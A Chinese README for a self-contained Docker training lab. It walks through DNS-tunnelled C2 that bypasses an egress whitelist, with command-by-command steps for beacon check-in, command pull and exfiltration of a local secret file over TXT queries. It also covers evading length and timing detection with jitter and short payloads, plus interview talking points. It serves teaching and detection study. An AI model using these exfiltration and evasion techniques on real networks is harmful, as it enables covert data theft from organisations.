# 出网白名单 + DNS 钓鱼马子靶场（egress-beacon）

题库 Q112 的配套靶场：**目标域设置出网白名单，怎么改钓鱼马子让员工机上线。**

两机单网，纯标准库实现（DNS 报文手搓、不装 dnspython/iodine），5 个 flag 递进，冷启动自检全绿。

> 授权边界：全程本地 Docker 隔离网络 `10.88.3.0/24`，不映射公网、不碰外部目标。
> 这是**理解检测与绕过原理**的教学靶场，不是可用于真实环境的攻击工具。

---

## 一句话本质

出网白名单挡的是「**连到陌生地址**」，不挡「**用被允许的目的地传数据**」。

DNS 通常必须在白名单里（员工机要解析域名），于是它成了一条天然的隐蔽信道：

```
员工机被锁：iptables OUTPUT 默认 DROP，只放行 UDP 53 → C2
马子做的事：把"上线/心跳/取命令/回传结果"编码进 DNS TXT 查询的子域名
C2 做的事：解析查询、记日志、在 TXT 响应里下发命令和 flag
外人看到的：一台员工机在不停地查 *.t.lab 的 TXT 记录
```

**防线看的是「目的地」，信道藏在「被允许的目的地」里**——这就是这类绕过的根因。

---

## 原理：DNS 为什么能当 C2 信道

### 一、白名单挡的是什么，没挡住什么

出网白名单工作在**网络层的"目的地"维度**：它看的是「你要连哪个 IP、哪个端口」，
不在白名单里就 DROP。所以它挡得住：

- `curl http://恶意IP:8080` —— TCP + 非常规端口
- 反弹 shell 连攻击者的 4444 —— TCP + 非常规端口
- SSH / RDP 外连 —— TCP

但它挡不住一件事：**目的地本身在白名单里**。DNS 解析是办公网的刚需，
员工机必须能查域名，所以 `UDP 53 → 内网 DNS` 几乎一定在放行列表里。
既然这一条通道通，那"往这个目的地发包"就合法——**信道藏在被允许的目的地里**。

这就是整类绕过的根因：防线只校验「去哪」，不校验「带的是什么」。

### 二、DNS 凭什么能搬数据

DNS 协议有三个特性，凑在一起刚好适合当双向信道：

- **查询名可以带任意子域**：`xxx.t.lab` 里的 `xxx` 由客户端决定，能塞编码后的数据。
- **TXT 记录能装任意文本**：响应里可以回一段字符串，正好当下发的命令。
- **UDP 无连接、请求-响应成对**：一次查询对应一次响应，天然是一轮消息交换。

于是把 C2 消息映射过去：

```
上线     → 查询名里编码主机名     tc.<HOST=employee的base32>.t.lab
取命令   → 固定格式的空查询       tg.x.t.lab        → TXT 响应回命令
回传结果 → 查询名里编码文件内容   tr.<内容的base32>.t.lab
```

外人看到的只是"一台机器在反复查 `*.t.lab` 的 TXT"——**流量目的地是正常的 DNS 服务器，
协议是正常的 DNS**，只是查询名里藏了东西。

### 三、DNS 报文逐字节（用靶场真实包拆）

L2 的 checkin 发的是 `HOST=employee`，编码后查询名是 `tc.JBHVGVB5MVWXA3DPPFSWK.t.lab`。
用 `beacon.py` 里 `build_query()` 的同一份逻辑构造，抓到的原始字节是 48 字节：

```
beef 0100 0001 0000 0000 0000
02 7463
15 4a424856475642354d56575841334450504653574b
01 74 03 6c6162 00
0010 0001
```

逐字段读（这就是 `dns_c2.py` 里 `parse_dns_name()` 在解析的东西）：

- `beef` — Transaction ID，客户端随机的 2 字节，用来把响应对上查询。
- `0100` — Flags。标准查询，RD=1（期望递归）。
- `0001 0000 0000 0000` — QDCOUNT=1 / ANCOUNT=0 / NSCOUNT=0 / ARCOUNT=0。问 1 条，其余为空。
- `02 7463` — 第一个标签：长度 2，内容 `tc`（`t`=类型位，`c`=checkin）。
- `15 4a42…574b` — 第二个标签：长度 0x15=21，内容是 base32 编码的 `HOST=employee`。
- `01 74 03 6c6162 00` — 标签 `t`(1) + 标签 `lab`(3) + `00` 结束符。
- `0010 0001` — QTYPE=16（TXT），QCLASS=1（IN）。

服务端要做的就是把这段字节反过来解开，从第二个标签里取出 payload。
**看懂这 48 个字节，DNS 隧道就没什么神秘的了**——它只是把数据放进了一个本来就该有的字段。

### 四、为什么用 base32 而不是 base64

DNS 域名标签有硬约束，编码必须迁就它：

- 标签大小写不敏感 → 不能靠大小写区分数据，base64 的白/黑字母作废。
- 标签只允许字母、数字、连字符 → base64 的 `+` `/` `=` 不能直接放进域名。
- 单个标签最长 63 字节，整个域名最长 253 字节。

base32 只用 `A-Z2-7`，天然满足前两条。代价是膨胀：每 5 字节数据变 8 个字符（1.6 倍）。
靶场里实测的编码长度（可直接对照 c2 日志里的查询名）：

- `employee` → `MVWXA3DPPFSWK`（13 字符）
- `HOST=employee` → `JBHVGVB5MVWXA3DPPFSWK`（21 字符）
- `OK` → `J5FQ`（4 字符）—— L5 改马子后回传就靠它压到极短
- `Q112DNS-TUNNEL-SECRET-CACHE`（27 字节）→ 44 字符
- `A`×52（未改马子的长 payload）→ 84 字符，超过检测阈值被丢

真实场景数据更大，就要**分片**——把长数据切成多个 ≤63 字节的标签、编上序号多发几次。
本靶场 flag 和文件内容都短，单标签够用，没实现分片（这是刻意简化，面试要说清）。

### 五、为什么拉取式 C2 更难挡

反弹 shell 是**推送式**：攻击者在一台机器上监听，受害者主动连过来。
防守方只要盯"内网主机主动外连陌生 IP"就能抓到。

DNS 型是**拉取式**：马子每隔一段时间主动去查一次 TXT，命令藏在响应里带回来。
**全程没有攻击者连进员工机的入站连接**，入站防火墙形同虚设；出站的那个连接
又是指向合法 DNS 服务器的。这是它在原理上更难检测的地方。

代价是延迟：命令要等下一次心跳才能送到。这就是 C2 设计里经典的
**隐蔽性 ↔ 实时性**取舍——本靶场用 1 秒间隔换教学演示的速度，真实马子会拉到几十秒甚至几分钟。

### 六、检测的原理（L5 在验什么）

白名单是粗粒度目的地过滤，挡不住信道内容。防守方要看的是**查询的行为特征**：

- **长度异常**：正常域名查询的子域很少超过 20 字符，base32 外带数据的查询名动辄 80+。
- **周期异常**：正常用户查域名是零散的，马子心跳是规律的高频请求。

所以 c2 从 stage 3 起加了两条规则（就是 `dns_c2.py` 的 `handle_message()`）：

- result 的 payload 标签 > 20 字符 → 丢弃
- 两次查询间隔 < 2 秒 → 丢弃

注意是**静默丢弃、不回包**：探测方只看到超时，分不清是网络故障还是被识别了。
马子的对抗就两点——把回传压成 `OK`（4 字符）、用 `jitter_sleep()` 随机延迟打破周期。
**检测看特征，绕过就改特征**——这条攻防对应是本靶场最值得带走的认知。

---

## 环境介绍（两机、镜像、网络、卷）

### 一、整体拓扑

```
egress-net (10.88.3.0/24)
  employee  10.88.3.10  ──UDP 53 only──▶  c2  10.88.3.53
                                          ├ 权威 DNS（TXT 信道）
                                          └ HTTP :8080（只用于 L1 对照）
```

单网段就够：这里要模拟的是"员工机被限制出站"，不是"跨网段横向"。
两机在同一二层网络，访问只受员工机自己的 iptables 约束——这样白名单的效果
才是可控、可解释的单变量，不会被上层路由/网关的额外策略干扰。

### 二、两个容器各自是什么

**employee（员工机）** — `sec-lab/egress-employee:1.0`

- 基础镜像 `python:3.12-alpine`。
- `apk add --no-cache iptables`（实测 iptables 1.8.10 / nf_tables），用来上出网白名单。
- 自带 Python 3.12 跑 `beacon.py`，标准库够用，不装任何第三方包。
- `cap_add: NET_ADMIN`：**为什么需要**——改 iptables 是内核级操作，没有这个 capability
  容器里会直接 `Operation not permitted`。这不是"提权演示"，是模拟企业终端已被管控的出网策略。
- 镜像里放两个"敏感文件"：`/opt/employee/note.txt`（L3 外带）和
  `/opt/employee/secret.txt`（L4 外带，等价飞书本地缓存）。
- 入口 `entrypoint.sh` 先执行 `firewall.sh` 上规则，再 `sleep infinity` 保持容器存活。

**c2（控制端）** — `sec-lab/egress-c2:1.0`

- 基础镜像同样是 `python:3.12-alpine`，只跑 `dns_c2.py`。
- 监听 UDP 53 当权威 DNS（内部端口，不映射宿主），另起 TCP 8080 只做 L1 对照。
- `/flags` **只读**挂进来：flag 是给玩家的通关凭证，员工机看不到也不该看到。
- `/var/log/c2` 挂出来存查询日志，就是自检末尾贴的那份证据。

### 三、网络配置为什么这么定

- 网段 `10.88.3.0/24`：宿主上已有十几个靶场网络，`10.88.1.0/24` 和
  `10.88.2.0/24` 被 tunnel-lab 占用，3.0 是构建前 `docker network inspect` 实测的空段。
  **别照搬别人的网段**——网段冲突会导致 compose 起不来，报的是模糊的 address pool 错误。
- 固定 IP（`10.88.3.10` / `10.88.3.53`）：员工机的 iptables 规则要写死 C2 的地址，
  IP 必须固定，否则每次容器重建规则就失效。
- **不映射任何端口到宿主**：`53/udp` 和 `8080/tcp` 只在靶场网络内可达。
  这是安全边界——靶场不该从外部碰得到。
- 依赖顺序 `depends_on: c2`：员工机起来时 C2 的 DNS 必须先就绪，否则第一次探测会超时。

### 四、compose 关键配置逐条说明

- `cap_add: NET_ADMIN`（employee）—— 上面讲过，改 iptables 必需。
- `volumes: ./flags:/flags:ro`（c2）—— `:ro` 是只读；flag 不该被容器内进程改写。
- `volumes: ./c2/logs:/var/log/c2`（c2）—— 日志落到宿主，容器重建也不丢证据。
- `x-logging` 日志轮转（10m × 3）—— 靶场会反复跑，防止 JSON 日志无限增长撑爆磁盘。
- `ipam.config.subnet` 显式指定 —— 不用 Docker 默认地址池（已被占满）。

### 五、宿主侧依赖

- Docker 29.7.2（本机实测版本）。
- 构建用 classic builder：`DOCKER_BUILDKIT=0 COMPOSE_DOCKER_CLI_BUILD=0`。
  **为什么**：本机沙箱不让 rename buildx 的活动记录文件，会报
  `failed to update builder last activity time ... operation not permitted`。
  这不是 Dockerfile 的问题，换 classic builder 就绕过了。
- 不需要装 dig / nslookup：发包和解析全在 Python 里手搓，宿主工具只是可选的自查手段。
- 不需要 Python 环境跑靶场：两个容器自带 Python；宿主只需要 `docker` 和 `sh`。

---

## 快速开始

```bash
cd /Users/liyuhang/代码库/靶场/egress-beacon

# 起环境（本机 buildx 的活动文件会被沙箱拦，用 classic builder 绕开）
DOCKER_BUILDKIT=0 COMPOSE_DOCKER_CLI_BUILD=0 docker compose -f compose.yml up -d --build

# 一键跑 5 关自检
sh scripts/check.sh

# 收尾
docker compose -f compose.yml down
```

自检会依次打印 5 个 flag，并在末尾贴出 c2 的查询日志。看到 `=== DONE ===` 且没有 FAIL 就是全绿。

---

## 五关详解（每关一条命令，逐条说为什么）

> **重跑任何一关之前，先执行这一条清状态**：
>
> ```bash
> docker exec egress-employee python3 /opt/employee/beacon.py reset
> ```
>
> c2 的关卡进度是**内存状态机**，单向递进、不会自动回到开头。跑到 L5 之后
> stage=4，检测规则一直开着：再发长 payload（`>20` 字符）或快速连续查询（`<2s`）
> 会被静默丢弃，表现就是 `TimeoutError: timed out`。`reset` 把 stage 清回 0，
> 然后从 L1 按顺序重跑即可，不用重启容器。
>
> 另外：**下面代码块里的 `# ...` 是说明文字，不要连着一起粘进 shell**。
> zsh 里如果粘贴格式不对会报 `command not found: #`。只执行不带 `#` 的那几行。

### L1｜白名单确实生效吗（先证伪再往前走）

```bash
# 对照 A：TCP 直连 C2 的 HTTP —— 应该失败（超时）
docker exec egress-employee python3 /opt/employee/beacon.py --expect-tcp-blocked

# 对照 B：DNS 查询 C2 —— 应该通
docker exec egress-employee python3 /opt/employee/beacon.py probe
```

**为什么先做这一步**：任何"绕过"结论都必须先证明"不绕就真的不通"。对照组 A 超时（iptables DROP），B 拿到 `flag{q112_dns_only_wl_works}`。两个请求打的是**同一个 IP**，唯一变量是协议和端口（TCP/8080 vs UDP/53）。这一步把后文所有结论钉在实证上——对应你一直强调的「看到非预期状态码先做跳过中间层的对照」。

**别被 traceback 骗了**：如果直接用 `socket.connect()` 手写对照 A，会抛出
`TimeoutError: timed out`——**这正是白名单生效的证据，不是出错**。第一次跑很容易
把它当成环境坏了。所以封装成 `--expect-tcp-blocked`：捕获超时后安静打印
`OK: TCP 8080 refused/dropped by whitelist`、退出码 0；万一 TCP 意外通了才报错退出。
**让预期内的失败看起来就是预期内的**，和 L5 的 `--expect-drop` 是同一个道理。

**代码在哪里**：`employee/firewall.sh` 里这一行就是牢笼：

```sh
iptables -P OUTPUT DROP                                    # 默认全丢
iptables -A OUTPUT -p udp -d 10.88.3.53 --dport 53 -j ACCEPT  # 唯一例外
```

### L2｜上线（checkin）

```bash
docker exec egress-employee python3 /opt/employee/beacon.py checkin
```

**为什么**：上线是 C2 的第一步——让控制端知道"有一台员工机活着"。马子把主机名编码进 `tc.<base32>.t.lab` 发出去，c2 回 `CHECKIN OK flag{...}`。

**DNS 查询名怎么来的**（`beacon.py` 的 `b32()` + `dns_send()`）：

```
发出的字符串 "HOST=employee" → base32(去=) → JBHVGVB5MVWXA3DPPFSWK
查询名                        → tc.JBHVGVB5MVWXA3DPPFSWK.t.lab
```

**为什么用 base32 不用 base64**：DNS 标签大小写不敏感、不能有 `+` `/` `=`。base32 只用 `A-Z2-7`，天然安全。代价是体积膨胀 1.6 倍——真实场景要分片，这里 flag 短，单标签够用。

### L3｜下发命令 + 结果外带

```bash
docker exec egress-employee python3 /opt/employee/beacon.py get
docker exec egress-employee python3 /opt/employee/beacon.py result "EMPLOYEE_HOSTNAME=employee SECRET_NOTE=local-cache-only"
```

**为什么分两条**：C2 是**拉取式**的——马子主动来取命令（`tg.x.t.lab`），执行后再把结果发回（`tr.<base32>.t.lab`）。全程没有"攻击者连进员工机"的入站连接，所以入站防火墙完全用不上。这是 DNS 型 C2 比反弹 shell 更难挡的原因。

c2 在结果里认出 `EMPLOYEE_HOSTNAME` 就判定 L3 通过，回 `L3 PASS flag{...}`，并下发下一条命令。

### L4｜外带"飞书本地缓存"

```bash
docker exec egress-employee python3 /opt/employee/beacon.py get
docker exec egress-employee python3 /opt/employee/beacon.py result "Q112DNS-TUNNEL-SECRET-CACHE"
```

上一条 `get` 应回 `CAT /opt/employee/secret.txt`，所以 `result` 回传的正是那个文件的内容。

**这关最容易踩的坑**：如果你在 L5 之后重跑这条 `result`，会看到 `TimeoutError: timed out`。
原因不是环境坏了——是 stage 已到 4、检测规则把 44 字符的长 payload 静默丢了（L5 讲的那两条规则）。
先 `beacon.py reset` 再从 L1 重跑。完整错误推理链见下方「坑 7」。

**为什么对应题目里的"看飞书"**：面试官问"上线员工机看他的飞书，没有常见远控怎么办"——真意不是远程桌面看屏幕，而是**拿到本地缓存里的凭据/数据**。这里 `secret.txt` 就是那个缓存文件，内容经 DNS 外带到 c2 日志。**不落盘、不起 GUI、不需要 ToDesk**，一条 TXT 查询就够了。

### L5｜马子改造：绕过检测模式

```bash
# 未改的马子：长 payload + 快节奏 → 被丢（超时无响应）
docker exec egress-employee python3 /opt/employee/beacon.py --expect-drop

# 改过的马子：短 payload + sleep/jitter → 通过
sleep 3
docker exec egress-employee python3 /opt/employee/beacon.py result "OK"
```

**为什么加这一关**：题目第二半问是"出网白名单怎么改马子"。白名单只是粗粒度目的地过滤，防守方还会看 **DNS 查询特征**——payload 太长、心跳太规律。所以 c2 从 stage 3 起启用两条检测：

```
① result 的 payload 标签 > 20 字符 → 静默丢弃
② 两次查询间隔 < 2 秒            → 静默丢弃
```

**静默丢弃（不回包）比直接拒绝更接近真实防守**：探测方只会看到超时，分不清是网络问题还是被识别了。马子的应对就是 `beacon.py` 里的 `jitter_sleep()`——随机休眠 3~5 秒打破固定周期，回传内容从一整段压缩成 `OK`。日志里能看到证据：

```
name=tr.IFAUCQKBIFAUCQKBIFAUCQKBIFAUCQKBIFAUCQKBIFAQ.t.lab   ← 52 字符
DROP long payload (len=52) stage=3                            ← 被识别
name=tr.J5FQ.t.lab                                            ← "OK"，7 秒后
L5 PASS flag{...}
```

---

## 单文件逐层拆解

### `c2/dns_c2.py`（权威 DNS + 控制端）

- `parse_dns_name()`：解析域名，含指针压缩（响应里的 `\xc0\x0c` 就是指向偏移 12 的压缩指针）。
- `build_txt_response()`：手工拼 DNS 响应——头 + 原问题 + 一条 TXT RR。`0x8180` = 标准响应 + 递归可用。
- `handle_message()`：状态机，按 `p/c/g/r` 四种类型推进 5 关；检测规则也在这里。
- `http_loop()`：附带 HTTP :8080，**只为 L1 对照**——证明 TCP 真的不通。

### `employee/beacon.py`（钓鱼马子）

- `build_query()` / `parse_txt()`：手搓 DNS 请求与响应解析，跟 c2 端一一对应。
- `dns_send()`：**整条 C2 信道的核心**，一次 UDP 往返 = 一条消息。
- `cmd_cat()`：读本机文件——L4"看飞书"的实现。
- `jitter_sleep()`：L5 的"改马子"——随机延迟打破心跳规律。

### `employee/firewall.sh`

两行规则就是整个"牢笼"。看懂 `OUTPUT DROP` + 单条 UDP 53 ACCEPT，就看懂了为什么 TCP 全废而 DNS 还能通。

---

## 错误推理链（这次踩的坑）

**坑 1：一开始把 L4 命令写成 `CAT /flags/l4_secret.txt`。**

`/flags` 是挂在 **c2** 上的只读卷，员工机根本看不到。而题目要的"看飞书"是读**员工机本地缓存**。写错的原因是把"flag 放哪"和"敏感数据在哪"混为一谈——flag 是给玩家的通关凭证，敏感数据是马子在目标机上读的东西，两者不在一台机器。改成员工机镜像里自己放的 `/opt/employee/secret.txt` 才对。

**坑 2：本机构建被沙箱的 buildx 活动文件拦截。**

`docker compose up --build` 报 `failed to update builder last activity time: rename ... operation not permitted`。这是工具沙箱不让 rename buildx 的活动记录文件，不是 Dockerfile 的问题。加 `DOCKER_BUILDKIT=0 COMPOSE_DOCKER_CLI_BUILD=0` 用 classic builder 就绕过了。**别因为构建报错就去改 Dockerfile。**

**坑 3：改了 beacon.py 但没重建镜像。**

源码挂在镜像里、不是 volume 挂进去的，`docker exec` 跑的是旧文件。改完必须 `up -d --build employee` 重建。改 c2 状态机时还要 `restart c2` 清状态，否则 stage 停在上一轮，自检会错乱。

**坑 4：自检里长 payload 超时会抛 Python traceback。**

虽然 `|| echo PASS` 能兜住，但满屏 traceback 看着像真失败。加了 `--expect-drop` 参数：捕获 `TimeoutError` 后安静打印"符合预期"、退出码 0。**让预期内的失败看起来就是预期内的**，这也是你写 prober 时一贯的要求。

**坑 5：L1 的 TCP 直连对照也抛 `TimeoutError: timed out`，看着像环境坏了。**

实际贴出来的报错是：

```
Traceback (most recent call last):
  File "<string>", line 1, in <module>
TimeoutError: timed out
```

排查时先分清"预期"和"故障"：查了容器状态（都在跑）、iptables（OUTPUT DROP + UDP53 ACCEPT 都在）、
DNS probe（正常返回 flag）——**只有 TCP 8080 超时，正是白名单生效的证据**。
错误结论是"环境坏了"，实测反证是"同一 IP 的 UDP 53 通、TCP 8080 不通，变量只有协议和端口"。
于是照坑 4 的办法封装成 `--expect-tcp-blocked`：捕获超时后安静打印 OK、退出码 0。

**坑 6：重复跑自检会状态错乱（L3 回 ACK、L4 提前通过）。**

c2 的关卡进度是**内存状态机**（stage 0~4）。上一次手动跑过一轮，stage 已经到 1，
再次 checkin 不会从头来，后续关卡全乱。修法是 `scripts/check.sh` 开头强制
`docker restart c2` 清状态，再用 probe 拿 flag 确认 DNS 就绪。
**顺带修掉一个错误的探活写法**：原来用 `bind(0.0.0.0:53)` 判断 DNS 起没起——
bind 成功反而说明端口空着、c2 没占住。改成"从员工机发一次 probe，拿到 flag 才算就绪"。

**坑 7：L5 之后重跑 L4 的 `result`，两条命令都 `TimeoutError`。**

用户实操贴出的报错（错误结论：环境坏了）：

```
File ".../beacon.py", line 228, in main  → do_get()     → TimeoutError: timed out
zsh: command not found: #
File ".../beacon.py", line 230, in main  → do_result()  → TimeoutError: timed out
```

**实测反证**（查 c2 日志，不是猜）：

```
DROP long payload (len=27) stage=3     ← result 的 payload 编码后 44 字符 > 20
DROP fast query (gap=0.64s) stage=3    ← get 与上一次查询间隔 0.64s < 2s
```

三条原因叠在一起：① stage 已到 4，检测规则一直生效；② L4 那条 payload 太长；
③ 两条命令连着发，间隔太短。还有个独立小问题：把 README 里的 `# 上一步会回…`
注释行一起粘进 zsh，触发 `command not found: #`。

**修法（三层）**：

1. 加 `reset` 命令（`tz.x.t.lab`，type=`z`）——一条命令把 stage 清回 0。
   关键细节：**reset 必须放在检测规则之前处理**，否则 stage≥3 时连重置请求
   都会被"快查询"规则丢掉，就永远清不回去了。这是实现时最容易漏的顺序。
2. `dns_send()` 超时不再甩裸 `TimeoutError`，改成可读提示，直接告诉用户
   "状态机已过 stage 3 或查询太快，请 reset 后从 L1 重跑"。
3. README 的 bash 代码块里不再放 `# ...` 注释行，避免粘贴时误执行。

**教训**：教学靶场的状态机必须提供"重来"入口，且重置请求不能被它自己的
检测规则挡住——否则用户一旦走到终点，就只能 restart 容器才能再练。

---

## 对齐 Q112 的面试话术

**一句话答案**：出网白名单按"目的地"过滤，绕法是让 C2 流量看起来像去白名单里的合法目标——借道允许的服务、用被放行的协议（DNS）、再把马子本身改小改慢；我搭了这个靶场验证到"改马子绕检测"这一层。

**追问预埋**：

- *"DNS 也被限制只能查内部域名呢？"* → 回到"借白名单合法服务"——只要员工机还要访问外网办公，就有可藏数据的通道；完全不出网只能靠物理/供应链，超出我边界。
- *"防守侧怎么真正挡？"* → 别只看目的地：EDR 看进程行为 + 流量侧看内容/周期（本靶场 L5 的两条检测就是简化版）+ DNS 层收敛到内部解析器。白名单 + 行为 + 内容三层，缺一层都有缝。
- *"这是你做过的项目吗？"* → 如实说这是**靶场验证**，不是真实钓鱼演练。我在 Q96/Q0-24 里把钓鱼标成"完全没碰"，这里补的是"原理 + 可复现的最小验证"，不升格成实战经历。

**诚实边界**：本靶场验证的是"DNS 信道能通 + 检测规则能拦 + 改马子能绕"这一条最小链，没有真实邮件投递、没有真实 EDR、没有真实企业白名单策略。**能讲清原理和验证过程，不等于做过红队实战**——这条线在面试里必须自己先划清楚。

---

## 文件清单

```
egress-beacon/
├── compose.yml              # 两机 + 10.88.3.0/24
├── c2/
│   ├── Dockerfile
│   └── dns_c2.py            # 权威 DNS + 状态机 + 日志
├── employee/
│   ├── Dockerfile           # alpine + iptables + python3
│   ├── entrypoint.sh        # 启动先上白名单
│   ├── firewall.sh          # OUTPUT DROP + UDP53 ACCEPT
│   └── beacon.py            # DNS 马子（含 jitter 改造）
├── flags/                   # 5 个 flag + l4_secret.txt
├── scripts/check.sh         # 冷启动自检
└── README.md
```
